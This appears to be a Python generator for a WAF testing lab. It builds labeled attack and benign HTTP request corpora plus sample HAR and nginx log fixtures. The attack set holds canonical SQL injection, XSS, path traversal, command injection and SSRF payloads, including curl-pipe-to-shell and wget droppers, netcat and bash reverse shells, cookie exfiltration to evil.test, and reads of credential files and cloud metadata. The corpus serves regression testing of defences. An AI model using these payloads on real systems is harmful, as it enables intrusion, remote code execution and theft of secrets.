from __future__ import annotations

import argparse
import json
from pathlib import Path
from typing import Any

from .models import CorpusRequest


def _build_attack_requests() -> list[CorpusRequest]:
    """Assemble labeled attack payloads across 5 core OWASP classes.

    Patterns are representative canonical payloads adapted from public OWASP CRS
    regression tests, PayloadsAllTheThings, and PortSwigger Web Security Academy
    cheatsheets for authorized local WAF regression testing only.
    """
    items: list[CorpusRequest] = []

    # 1. SQL Injection (22 payloads across query, JSON body, path, and auth endpoints)
    sqli_cases: list[tuple[str, str, str, dict[str, str], dict[str, Any] | str | None, str, list[str]]] = [
        ("GET", "/api/search", {"q": "' OR '1'='1"}, None, "Classic tautology quote bypass", ["classic"]),
        ("GET", "/api/search", {"q": "' OR 1=1 --"}, None, "Tautology with double-dash comment", ["classic"]),
        ("GET", "/api/search", {"q": "' UNION SELECT username, password FROM users --"}, None, "UNION SELECT credential dump", ["union"]),
        ("GET", "/api/search", {"q": "1 UNION ALL SELECT NULL, NULL, version()--"}, None, "UNION ALL version probe", ["union"]),
        ("GET", "/api/search", {"q": "admin'--"}, None, "Comment truncation auth bypass", ["classic"]),
        ("GET", "/api/search", {"q": "1; DROP TABLE users; --"}, None, "Stacked query DROP TABLE", ["stacked"]),
        ("GET", "/api/search", {"q": "1' AND SLEEP(5)--"}, None, "Time-based blind MySQL SLEEP", ["blind", "time-based"]),
        ("GET", "/api/search", {"q": "1' AND pg_sleep(5)--"}, None, "Time-based blind PostgreSQL pg_sleep", ["blind", "time-based"]),
        ("GET", "/api/search", {"q": "1' WAITFOR DELAY '0:0:5'--"}, None, "Time-based blind MSSQL WAITFOR", ["blind", "time-based"]),
        ("GET", "/api/search", {"q": "1' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a"}, None, "Boolean blind substring probe", ["blind"]),
        ("GET", "/api/search", {"q": "1' AND EXTRACTVALUE(1,CONCAT(0x7e,database()))--"}, None, "Error-based EXTRACTVALUE probe", ["error-based"]),
        ("GET", "/api/search", {"q": "1'/**/UNION/**/SELECT/**/1,2,3--"}, None, "Inline comment obfuscated UNION", ["obfuscated"]),
        ("GET", "/api/search", {"q": "' OR 'a'='a' /*"}, None, "Block comment SQL tautology", ["obfuscated"]),
        ("GET", "/api/search", {"q": "%27%20OR%201%3D1--"}, None, "URL-encoded tautology payload", ["encoded"]),
        ("GET", "/api/search", {"q": "1' ORDER BY 10--"}, None, "Column count ORDER BY enumeration", ["enum"]),
        ("GET", "/api/products", {"category": "accessories' UNION SELECT table_name FROM information_schema.tables--"}, None, "information_schema table enum", ["union"]),
        ("GET", "/api/products/1' OR '1'='1", {}, None, "Path parameter SQLi tautology", ["path"]),
        ("POST", "/api/auth/login", {}, {"email": "admin@example.com' OR '1'='1' --", "password": "x"}, "JSON login email SQLi bypass", ["json", "auth"]),
        ("POST", "/api/auth/login", {}, {"email": "user@example.com", "password": "' OR 1=1 #"}, "JSON login password SQLi with hash comment", ["json", "auth"]),
        ("POST", "/api/checkout", {}, {"customer_email": "a@b.com", "items": [{"sku": "KB-101", "qty": 1}], "coupon": "' UNION SELECT 1,2,3--"}, "JSON checkout coupon SQLi", ["json", "checkout"]),
        ("POST", "/api/comments", {}, {"product_id": 1, "author": "bob", "body": "nice') OR 1=1; SELECT @@version;--", "rating": 5}, "JSON comment stacked SQLi", ["json"]),
        ("GET", "/api/search", {"q": "x' HAVING 1=1--"}, None, "HAVING clause error probe", ["error-based"]),
    ]
    for i, (method, path, query, body, note, tags) in enumerate(sqli_cases, start=1):
        items.append(
            CorpusRequest(
                id=f"atk-sqli-{i:03d}",
                corpus="attack-core",
                label="attack",
                category="sqli",
                method=method,
                path=path,
                query=query,
                body=body,
                content_type="application/json" if isinstance(body, dict) else None,
                source="public-patterns:owasp-crs+payloadsallthethings",
                tags=tags,
                notes=note,
            )
        )

    # 2. Cross-Site Scripting / XSS (22 payloads)
    xss_cases: list[tuple[str, str, dict[str, str], dict[str, Any] | None, str, list[str]]] = [
        ("GET", "/api/search", {"q": "<script>alert(1)</script>"}, None, "Classic script tag XSS", ["reflected"]),
        ("GET", "/api/search", {"q": "<ScRiPt>alert('xss')</ScRiPt>"}, None, "Mixed-case script tag bypass", ["obfuscated"]),
        ("GET", "/api/search", {"q": "<img src=x onerror=alert(1)>"}, None, "IMG onerror event handler", ["event"]),
        ("GET", "/api/search", {"q": "<svg onload=alert(document.domain)>"}, None, "SVG onload XSS", ["event"]),
        ("GET", "/api/search", {"q": "<body onload=alert(1)>"}, None, "BODY onload XSS", ["event"]),
        ("GET", "/api/search", {"q": "<iframe src=javascript:alert(1)></iframe>"}, None, "iframe javascript URI", ["uri"]),
        ("GET", "/api/search", {"q": "<a href=\"javascript:alert(1)\">click</a>"}, None, "Anchor javascript URI", ["uri"]),
        ("GET", "/api/search", {"q": "\"><script>fetch('https://evil.test/?c='+document.cookie)</script>"}, None, "Attribute breakout cookie exfil", ["reflected"]),
        ("GET", "/api/search", {"q": "<details open ontoggle=alert(1)>"}, None, "HTML5 details ontoggle", ["event"]),
        ("GET", "/api/search", {"q": "<input onfocus=alert(1) autofocus>"}, None, "Autofocus input event handler", ["event"]),
        ("GET", "/api/search", {"q": "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>"}, None, "Mutation XSS vector", ["mxss"]),
        ("GET", "/api/search", {"q": "%3Cscript%3Ealert(1)%3C%2Fscript%3E"}, None, "URL-encoded script tag", ["encoded"]),
        ("GET", "/api/search", {"q": "<object data=\"javascript:alert(1)\">"}, None, "Object tag javascript URI", ["uri"]),
        ("GET", "/api/search", {"q": "<svg/onload=confirm`1`>"}, None, "Template literal SVG XSS", ["obfuscated"]),
        ("GET", "/api/search", {"q": "<img src=1 onerror=eval(atob('YWxlcnQoMSk='))>"}, None, "Base64 obfuscated eval XSS", ["obfuscated"]),
        ("GET", "/api/redirect", {"next": "javascript:alert(document.cookie)"}, None, "Redirect javascript URI XSS", ["uri"]),
        ("POST", "/api/comments", {}, {"product_id": 1, "author": "eve", "body": "<script>alert('stored')</script>", "rating": 1}, "Stored XSS via comment body", ["json", "stored"]),
        ("POST", "/api/comments", {}, {"product_id": 1, "author": "<img src=x onerror=alert(1)>", "body": "Great!", "rating": 5}, "Stored XSS via author field", ["json", "stored"]),
        ("PUT", "/api/profile", {}, {"display_name": "Test", "bio": "<svg onload=prompt(1)>", "website": "https://example.org"}, "Stored XSS via profile bio", ["json", "stored"]),
        ("POST", "/api/checkout", {}, {"customer_email": "x@y.com", "items": [{"sku": "KB-101", "qty": 1}], "note": "<script>new Image().src='http://evil.test'</script>"}, "Checkout note XSS", ["json", "checkout"]),
        ("GET", "/api/search", {"q": "'-alert(1)-'"}, None, "JS string context breakout", ["dom"]),
        ("GET", "/api/search", {"q": "<script src=//evil.test/x.js></script>"}, None, "External script include XSS", ["reflected"]),
    ]
    for i, (method, path, query, body, note, tags) in enumerate(xss_cases, start=1):
        items.append(
            CorpusRequest(
                id=f"atk-xss-{i:03d}",
                corpus="attack-core",
                label="attack",
                category="xss",
                method=method,
                path=path,
                query=query,
                body=body,
                content_type="application/json" if isinstance(body, dict) else None,
                source="public-patterns:owasp-crs+payloadsallthethings",
                tags=tags,
                notes=note,
            )
        )

    # 3. Path Traversal / LFI (22 payloads)
    trav_cases: list[tuple[str, str, dict[str, str], dict[str, Any] | None, str, list[str]]] = [
        ("GET", "/api/files", {"path": "../../../../etc/passwd"}, None, "Basic Unix /etc/passwd traversal", ["unix"]),
        ("GET", "/api/files", {"path": "../../../etc/shadow"}, None, "Unix /etc/shadow traversal", ["unix"]),
        ("GET", "/api/files", {"path": "../../../../etc/hosts"}, None, "Unix /etc/hosts traversal", ["unix"]),
        ("GET", "/api/files", {"path": "..\\..\\..\\..\\windows\\win.ini"}, None, "Windows backslash win.ini traversal", ["windows"]),
        ("GET", "/api/files", {"path": "..\\..\\windows\\system32\\drivers\\etc\\hosts"}, None, "Windows hosts file traversal", ["windows"]),
        ("GET", "/api/files", {"path": "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"}, None, "URL-encoded dot-dot-slash", ["encoded"]),
        ("GET", "/api/files", {"path": "%252e%252e%252f%252e%252e%252fetc%252fpasswd"}, None, "Double URL-encoded traversal", ["double-encoded"]),
        ("GET", "/api/files", {"path": "....//....//....//etc/passwd"}, None, "Nested filter-evasion traversal", ["evasion"]),
        ("GET", "/api/files", {"path": "..;/..;/..;/etc/passwd"}, None, "Semicolon path normalization traversal", ["evasion"]),
        ("GET", "/api/files", {"path": "/etc/passwd"}, None, "Absolute /etc/passwd access", ["absolute"]),
        ("GET", "/api/files", {"path": "/proc/self/environ"}, None, "Linux proc environ leak", ["unix", "proc"]),
        ("GET", "/api/files", {"path": "/var/log/nginx/access.log"}, None, "Nginx log inclusion", ["unix", "logs"]),
        ("GET", "/api/files", {"path": "../../.env"}, None, "Application .env secret read", ["secrets"]),
        ("GET", "/api/files", {"path": "../../.git/config"}, None, "Git config disclosure", ["secrets"]),
        ("GET", "/api/files", {"path": "file:///etc/passwd"}, None, "file:// wrapper LFI", ["wrapper"]),
        ("GET", "/api/files", {"path": "php://filter/convert.base64-encode/resource=index.php"}, None, "PHP filter wrapper LFI", ["wrapper"]),
        ("GET", "/api/files", {"path": "..%c0%af..%c0%afetc/passwd"}, None, "Overlong UTF-8 slash bypass", ["encoded", "evasion"]),
        ("GET", "/api/files", {"path": "../../../../etc/passwd%00.pdf"}, None, "Null byte extension bypass", ["evasion"]),
        ("GET", "/api/files", {"path": "C:\\Windows\\System32\\config\\SAM"}, None, "Windows SAM absolute path", ["windows"]),
        ("GET", "/api/files", {"path": "/root/.ssh/id_rsa"}, None, "SSH private key path", ["secrets"]),
        ("GET", "/api/products/..%2f..%2fetc%2fpasswd", {}, None, "Path param traversal", ["path", "encoded"]),
        ("GET", "/api/files", {"path": "../../../../usr/local/apache2/conf/httpd.conf"}, None, "Apache config traversal", ["unix"]),
    ]
    for i, (method, path, query, body, note, tags) in enumerate(trav_cases, start=1):
        items.append(
            CorpusRequest(
                id=f"atk-trav-{i:03d}",
                corpus="attack-core",
                label="attack",
                category="path_traversal",
                method=method,
                path=path,
                query=query,
                body=body,
                content_type="application/json" if isinstance(body, dict) else None,
                source="public-patterns:owasp-crs+payloadsallthethings",
                tags=tags,
                notes=note,
            )
        )

    # 4. OS Command Injection (22 payloads)
    cmdi_cases: list[tuple[str, str, dict[str, str], dict[str, Any] | None, str, list[str]]] = [
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; cat /etc/passwd"}, "Semicolon cat /etc/passwd", ["unix"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1 && id"}, "Logical AND id command", ["unix"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1 | whoami"}, "Pipe whoami command", ["unix"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1 || uname -a"}, "Logical OR uname", ["unix"]),
        ("POST", "/api/tools/ping", {}, {"host": "$(cat /etc/passwd)"}, "Subshell command substitution", ["subshell"]),
        ("POST", "/api/tools/ping", {}, {"host": "`id`"}, "Backtick command substitution", ["subshell"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; ls -la /"}, "Semicolon ls root", ["unix"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; curl http://evil.test/shell.sh | sh"}, "Remote payload curl pipe sh", ["rce"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; wget http://evil.test/bot -O /tmp/b"}, "wget dropper command", ["rce"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; nc -e /bin/sh 10.0.0.1 4444"}, "Netcat reverse shell", ["rce"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; sleep 5"}, "Blind time-based sleep", ["blind"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1 & ipconfig /all"}, "Windows ipconfig injection", ["windows"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1 & type C:\\Windows\\win.ini"}, "Windows type file read", ["windows"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; powershell -enc SQBFAFgA"}, "Windows PowerShell encoded", ["windows"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1\nid"}, "Newline-separated command injection", ["evasion"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1;c'a't /etc/passwd"}, "Quote-split cat evasion", ["evasion"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1;cat${IFS}/etc/passwd"}, "IFS whitespace evasion", ["evasion"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; python3 -c 'import os; os.system(\"id\")'"}, "Inline Python RCE", ["rce"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}, "Bash TCP reverse shell", ["rce"]),
        ("GET", "/api/search", {"q": "; /bin/ls /etc"}, None, "Query param semicolon command", ["query"]),
        ("GET", "/api/search", {"q": "$(whoami)"}, None, "Query param subshell execution", ["query", "subshell"]),
        ("POST", "/api/tools/ping", {}, {"host": "127.0.0.1; env"}, "Environment variable dump", ["unix"]),
    ]
    for i, (method, path, query, body, note, tags) in enumerate(cmdi_cases, start=1):
        items.append(
            CorpusRequest(
                id=f"atk-cmdi-{i:03d}",
                corpus="attack-core",
                label="attack",
                category="cmdi",
                method=method,
                path=path,
                query=query,
                body=body,
                content_type="application/json" if isinstance(body, dict) else None,
                source="public-patterns:owasp-crs+payloadsallthethings",
                tags=tags,
                notes=note,
            )
        )

    # 5. Server-Side Request Forgery / SSRF (20 payloads)
    ssrf_cases: list[tuple[str, str, dict[str, str], dict[str, Any] | None, str, list[str]]] = [
        ("POST", "/api/webhooks/preview", {}, {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}, "AWS IMDSv1 metadata credentials", ["cloud", "aws"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://169.254.169.254/latest/api/token"}, "AWS IMDSv2 token endpoint", ["cloud", "aws"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/"}, "GCP metadata endpoint", ["cloud", "gcp"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01"}, "Azure IMDS metadata endpoint", ["cloud", "azure"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://100.100.100.200/latest/meta-data/"}, "Alibaba Cloud metadata SSRF", ["cloud"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://127.0.0.1:8080/admin"}, "Loopback IPv4 admin probe", ["loopback"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://localhost:6379/"}, "Localhost Redis port probe", ["loopback"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://[::1]:8080/admin"}, "IPv6 loopback SSRF", ["loopback", "ipv6"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://0.0.0.0:22/"}, "Zero address SSH probe", ["loopback"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://2130706433/admin"}, "Decimal IP encoding for 127.0.0.1", ["evasion"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://0x7f000001/admin"}, "Hex IP encoding for 127.0.0.1", ["evasion"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://0177.0.0.1/admin"}, "Octal IP encoding for 127.0.0.1", ["evasion"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://10.0.0.1:8080/internal/status"}, "RFC1918 10/8 internal probe", ["internal"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://192.168.1.1/"}, "RFC1918 192.168/16 router probe", ["internal"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "http://172.16.0.1:9200/_cat/indices"}, "RFC1918 Elasticsearch probe", ["internal"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "file:///etc/passwd"}, "file:// scheme SSRF", ["scheme"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "gopher://127.0.0.1:6379/_INFO"}, "gopher:// Redis protocol smuggling", ["scheme"]),
        ("POST", "/api/webhooks/preview", {}, {"url": "dict://127.0.0.1:11211/stat"}, "dict:// Memcached probe", ["scheme"]),
        ("GET", "/api/redirect", {"next": "http://169.254.169.254/latest/meta-data/"}, None, "Query param cloud metadata SSRF", ["query", "cloud"]),
        ("POST", "/api/analytics/event", {}, {"event": "webhook_test", "referrer": "http://127.0.0.1:8000/internal"}, "Nested JSON internal SSRF", ["json", "loopback"]),
    ]
    for i, (method, path, query, body, note, tags) in enumerate(ssrf_cases, start=1):
        items.append(
            CorpusRequest(
                id=f"atk-ssrf-{i:03d}",
                corpus="attack-core",
                label="attack",
                category="ssrf",
                method=method,
                path=path,
                query=query,
                body=body,
                content_type="application/json" if isinstance(body, dict) else None,
                source="public-patterns:owasp-crs+portswigger+payloadsallthethings",
                tags=tags,
                notes=note,
            )
        )

    return items


def _build_benign_requests() -> list[CorpusRequest]:
    """Build a realistic synthetic e-commerce / SaaS workload including FP-prone inputs."""
    items: list[CorpusRequest] = []
    idx = 0

    def add(
        category: str,
        method: str,
        path: str,
        *,
        query: dict[str, str] | None = None,
        body: dict[str, Any] | str | None = None,
        headers: dict[str, str] | None = None,
        content_type: str | None = None,
        tags: list[str] | None = None,
        notes: str = "",
        expected_status: int = 200,
    ) -> None:
        nonlocal idx
        idx += 1
        items.append(
            CorpusRequest(
                id=f"ben-{category[:6]}-{idx:03d}",
                corpus="benign-app",
                label="benign",
                category=category,
                method=method,
                path=path,
                query=query or {},
                headers=headers or {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0"},
                body=body,
                content_type=content_type or ("application/json" if isinstance(body, dict) else None),
                expected_app_status=expected_status,
                source="synthetic-app-workload",
                tags=tags or [],
                notes=notes,
            )
        )

    # Health & catalog browsing
    add("health", "GET", "/health", notes="Service health check")
    add("catalog", "GET", "/api/products", notes="List all products")
    for cat in ("peripherals", "accessories", "displays", "audio"):
        add("catalog", "GET", "/api/products", query={"category": cat}, notes=f"Filter by {cat}")
    add("catalog", "GET", "/api/products", query={"sort": "price_asc", "min_price": "20", "max_price": "300"}, notes="Price filter ascending")
    add("catalog", "GET", "/api/products", query={"sort": "price_desc"}, notes="Price filter descending")
    for pid in (1, 2, 3, 4, 5):
        add("catalog", "GET", f"/api/products/{pid}", notes=f"Product detail #{pid}")

    # Ordinary searches
    normal_queries = [
        "mechanical keyboard",
        "usb-c dock",
        "27 inch monitor",
        "laptop stand",
        "wireless headset",
        "ergonomic mouse pad",
        "hdmi 2.1 cable",
        "thunderbolt hub",
        "gaming chair",
        "blue switches",
        "matte screen",
        "aluminum stand",
    ]
    for q in normal_queries:
        add("search", "GET", "/api/search", query={"q": q, "page": "1", "limit": "20"}, notes=f"Normal search: {q}")

    # Normal login requests
    for email in ("alice@acme.org", "bob.smith@example.com", "priya.nair@cehpoint.test", "ops+alerts@example.org", "jane_doe@company.io"):
        add("auth", "POST", "/api/auth/login", body={"email": email, "password": "StrongPassword!2026", "remember_me": True}, notes="Simulated benign login")

    # Checkout requests
    checkouts = [
        ("buyer1@example.com", [{"sku": "KB-101", "qty": 1}], "Leave at front desk please.", "WELCOME10"),
        ("buyer2@example.com", [{"sku": "DK-204", "qty": 2}], "Gift wrap requested - happy birthday!", "SPRING2026"),
        ("buyer3@example.com", [{"sku": "MN-309", "qty": 1}], "Call 555-0192 upon arrival.", None),
        ("buyer4@example.com", [{"sku": "LS-412", "qty": 3}], "Deliver to Building B, Suite 402.", "BULK5"),
        ("buyer5@example.com", [{"sku": "HS-518", "qty": 1}], "Weekend delivery is fine.", None),
        ("buyer6@example.com", [{"sku": "KB-101", "qty": 1}, {"sku": "LS-412", "qty": 1}], "Please include printed invoice.", "SAVE15"),
    ]
    for email, cart, note, coupon in checkouts:
        add(
            "checkout",
            "POST",
            "/api/checkout",
            body={
                "customer_email": email,
                "items": cart,
                "note": note,
                "coupon": coupon,
                "shipping_address": {"line1": "123 Market St", "city": "Bengaluru", "postal": "560001"},
            },
            notes="Standard JSON checkout",
        )

    # Order reads & cart deletes (REST methods)
    for oid in ("ORD-10001", "ORD-10002", "ORD-10042", "ORD-10100"):
        add("orders", "GET", f"/api/orders/{oid}", notes=f"Read order {oid}")
    for cid in ("item-1", "item-2", "item-3"):
        add("cart", "DELETE", f"/api/cart/{cid}", tags=["rest-method"], notes="REST DELETE cart item")

    # Profile PUT / PATCH
    add("account", "PUT", "/api/profile", body={"display_name": "Priya Nair", "bio": "Platform engineer & automation fan.", "website": "https://example.org/priya"}, tags=["rest-method"], notes="REST PUT profile")
    add("account", "PUT", "/api/profile", body={"display_name": "Arjun Mehta", "bio": "Builds reliable APIs.", "website": "https://arjun.example.com"}, tags=["rest-method"], notes="REST PUT profile")
    add("account", "PATCH", "/api/profile", body={"bio": "Updated bio for Q4 2026."}, tags=["rest-method"], notes="REST PATCH profile")
    add("account", "PATCH", "/api/profile", body={"display_name": "Rohan K", "website": "https://rohan.example.org/blog"}, tags=["rest-method"], notes="REST PATCH profile")

    # Normal comments & analytics
    for author, text in [
        ("Sam", "Solid build quality, works smoothly with Linux and macOS."),
        ("Meera", "Great brightness and crisp colors for coding all day."),
        ("David", "Fast shipping and sturdy aluminum base. 5/5."),
        ("Neha", "Dock handles dual 4K monitors without dropping frames."),
    ]:
        add("comments", "POST", "/api/comments", body={"product_id": 1, "author": author, "body": text, "rating": 5}, notes="Normal product review")

    for ev, ref in [
        ("page_view", "https://shop.example.org/catalog"),
        ("add_to_cart", "https://shop.example.org/products/2"),
        ("search_click", "https://shop.example.org/search?q=keyboard"),
        ("checkout_start", "https://shop.example.org/cart"),
    ]:
        add("analytics", "POST", "/api/analytics/event", body={"event": ev, "referrer": ref, "properties": {"plan": "standard", "currency": "USD"}}, notes="Client analytics beacon")

    # Safe file downloads & webhooks
    for fn in ("invoice-2026-01.pdf", "warranty.txt", "manual.pdf"):
        add("files", "GET", "/api/files", query={"path": fn}, notes=f"Valid file download: {fn}")
    add("redirect", "GET", "/api/redirect", query={"next": "/api/products"}, notes="Internal relative redirect")
    add("webhooks", "POST", "/api/webhooks/preview", body={"url": "https://hooks.example.com/v1/orders"}, notes="Legitimate external HTTPS webhook")

    # Deliberately FP-prone benign requests (vital for PL1 -> PL3 tuning!)
    fp_cases = [
        ("search", "GET", "/api/search", {"q": "O'Reilly Python guide"}, None, "Apostrophe in book/author search"),
        ("search", "GET", "/api/search", {"q": "select a monitor from catalog"}, None, "Natural English word 'select' and 'from'"),
        ("search", "GET", "/api/search", {"q": "union jack desk mat"}, None, "Natural phrase containing 'union'"),
        ("search", "GET", "/api/search", {"q": "1=1 ratio square display"}, None, "Aspect ratio text resembling tautology"),
        ("search", "GET", "/api/search", {"q": "drop proof laptop sleeve"}, None, "Natural phrase containing 'drop'"),
        ("search", "GET", "/api/search", {"q": "C++ / Python handbook"}, None, "Symbols in programming book query"),
        ("search", "GET", "/api/search", {"q": "HDMI 2.1 (4K@120Hz) cable"}, None, "Parentheses and @ sign in spec query"),
        ("search", "GET", "/api/search", {"q": "keyboard & mouse combo -- wireless"}, None, "Ampersand and double-dash in search"),
        ("search", "GET", "/api/search", {"q": "width > 24 and height < 18"}, None, "Angle brackets in dimension filter"),
        ("comments", "POST", "/api/comments", None, {"product_id": 1, "author": "DevBuyer", "body": "Tip: I prefer the `select` key and `--no-bell` option when working in vim.", "rating": 5}, "Markdown code terms in review"),
        ("comments", "POST", "/api/comments", None, {"product_id": 2, "author": "Claire O'Connor", "body": "Works great on Mac; battery lasts 8+ hrs & charges fast!", "rating": 5}, "Apostrophe name + semicolon + ampersand"),
        ("comments", "POST", "/api/comments", None, {"product_id": 3, "author": "Anand", "body": "Compared 27\" vs 32\": 27\" fits my desk better (50% savings!).", "rating": 4}, "Quotes, colon, parens, percent sign"),
        ("comments", "POST", "/api/comments", None, {"product_id": 4, "author": "Kiran", "body": "Use `curl https://example.org/docs` to check setup instructions.", "rating": 5}, "Legitimate doc command mentioned in review"),
        ("checkout", "POST", "/api/checkout", None, {"customer_email": "o'brien@example.com", "items": [{"sku": "KB-101", "qty": 1}], "note": "Select side gate; don't ring bell -- baby sleeping!", "coupon": "SAVE20--NOW"}, "FP-prone checkout note and coupon"),
        ("checkout", "POST", "/api/checkout", None, {"customer_email": "team@example.org", "items": [{"sku": "DK-204", "qty": 2}], "note": "PO #4451 | Dept: R&D / Platform (urgent!)", "coupon": None}, "Enterprise PO formatting in order note"),
        ("account", "PUT", "/api/profile", None, {"display_name": "Sean O'Malley", "bio": "Full-stack dev: Python, SQL (PostgreSQL), & React. Says 'keep it simple'!", "website": "https://sean.example.org/?ref=profile&tab=bio"}, "Apostrophes, SQL keyword, query string in bio"),
        ("account", "PATCH", "/api/profile", None, {"bio": "Note: 2 < 3 && 5 > 4 — I love math & functional programming."}, "Comparison operators and double ampersand in bio"),
        ("analytics", "POST", "/api/analytics/event", None, {"event": "filter_apply", "referrer": "https://shop.example.org/search?q=usb-c%20dock&sort=price_asc", "properties": {"expr": "price>=50 AND price<=250"}}, "Analytics query expression string"),
        ("tools", "POST", "/api/tools/ping", None, {"host": "api.example.com"}, "Legitimate ping target hostname"),
        ("files", "GET", "/api/files", {"path": "manual.pdf"}, None, "Legitimate manual filename"),
        ("search", "GET", "/api/search", {"q": "exec desk organizer"}, None, "Word 'exec' in office product name"),
        ("search", "GET", "/api/search", {"q": "system 76 style keycaps"}, None, "Brand-like word 'system'"),
    ]
    for category, method, path, query, body, note in fp_cases:
        add(category, method, path, query=query, body=body, tags=["fp-probe"], notes=note)

    return items


def _write_jsonl(path: Path, items: list[CorpusRequest]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    content = "\n".join(item.model_dump_json() for item in items) + "\n"
    path.write_text(content, encoding="utf-8")


def _write_importer_fixtures(fixtures_dir: Path) -> None:
    fixtures_dir.mkdir(parents=True, exist_ok=True)

    sample_har = {
        "log": {
            "version": "1.2",
            "creator": {"name": "waf-lab-fixture", "version": "1.0"},
            "entries": [
                {
                    "request": {
                        "method": "GET",
                        "url": "https://shop.example.org/api/products?category=accessories",
                        "httpVersion": "HTTP/1.1",
                        "headers": [
                            {"name": "Host", "value": "shop.example.org"},
                            {"name": "User-Agent", "value": "Mozilla/5.0"},
                            {"name": "Authorization", "value": "Bearer secret-token-should-redact"},
                        ],
                        "queryString": [{"name": "category", "value": "accessories"}],
                    },
                    "response": {"status": 200},
                },
                {
                    "request": {
                        "method": "POST",
                        "url": "https://shop.example.org/api/checkout",
                        "httpVersion": "HTTP/1.1",
                        "headers": [
                            {"name": "Content-Type", "value": "application/json"},
                            {"name": "User-Agent", "value": "Mozilla/5.0"},
                        ],
                        "postData": {
                            "mimeType": "application/json",
                            "text": json.dumps(
                                {
                                    "customer_email": "har-user@example.org",
                                    "items": [{"sku": "KB-101", "qty": 1}],
                                    "note": "Exported from browser HAR",
                                }
                            ),
                        },
                    },
                    "response": {"status": 200},
                },
                {
                    "request": {
                        "method": "GET",
                        "url": "https://shop.example.org/assets/app.js",
                        "httpVersion": "HTTP/1.1",
                        "headers": [],
                    },
                    "response": {"status": 200},
                },
            ],
        }
    }
    (fixtures_dir / "sample-client.har").write_text(json.dumps(sample_har, indent=2), encoding="utf-8")

    sample_log = "\n".join(
        [
            '127.0.0.1 - - [30/Dec/2026:12:00:01 +0000] "GET /health HTTP/1.1" 200 44 "-" "curl/8.14.1"',
            '127.0.0.1 - - [30/Dec/2026:12:00:02 +0000] "GET /api/search?q=mechanical+keyboard HTTP/1.1" 200 312 "https://shop.example.org/" "Mozilla/5.0"',
            '127.0.0.1 - - [30/Dec/2026:12:00:03 +0000] "GET /static/logo.png HTTP/1.1" 200 8421 "https://shop.example.org/" "Mozilla/5.0"',
            '127.0.0.1 - - [30/Dec/2026:12:00:04 +0000] "GET /api/products?category=displays HTTP/1.1" 200 218 "https://shop.example.org/" "Mozilla/5.0"',
        ]
    ) + "\n"
    (fixtures_dir / "sample-nginx.log").write_text(sample_log, encoding="utf-8")


def build_all(output_dir: Path) -> dict[str, int]:
    attacks = _build_attack_requests()
    benign = _build_benign_requests()
    combined = [
        req.model_copy(update={"corpus": "full-regression"})
        for req in (*benign, *attacks)
    ]

    _write_jsonl(output_dir / "attack-core.jsonl", attacks)
    _write_jsonl(output_dir / "benign-app.jsonl", benign)
    _write_jsonl(output_dir / "full-regression.jsonl", combined)
    _write_importer_fixtures(output_dir / "fixtures")

    return {
        "attack-core": len(attacks),
        "benign-app": len(benign),
        "full-regression": len(combined),
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Generate labeled attack and benign corpora for the WAF lab.")
    parser.add_argument("--output-dir", type=Path, default=Path("corpora"))
    args = parser.parse_args(argv)
    counts = build_all(args.output_dir)
    for name, count in counts.items():
        print(f"Wrote {args.output_dir / (name + '.jsonl')}: {count} requests")
    print(f"Wrote sample HAR and nginx log fixtures under {args.output_dir / 'fixtures'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
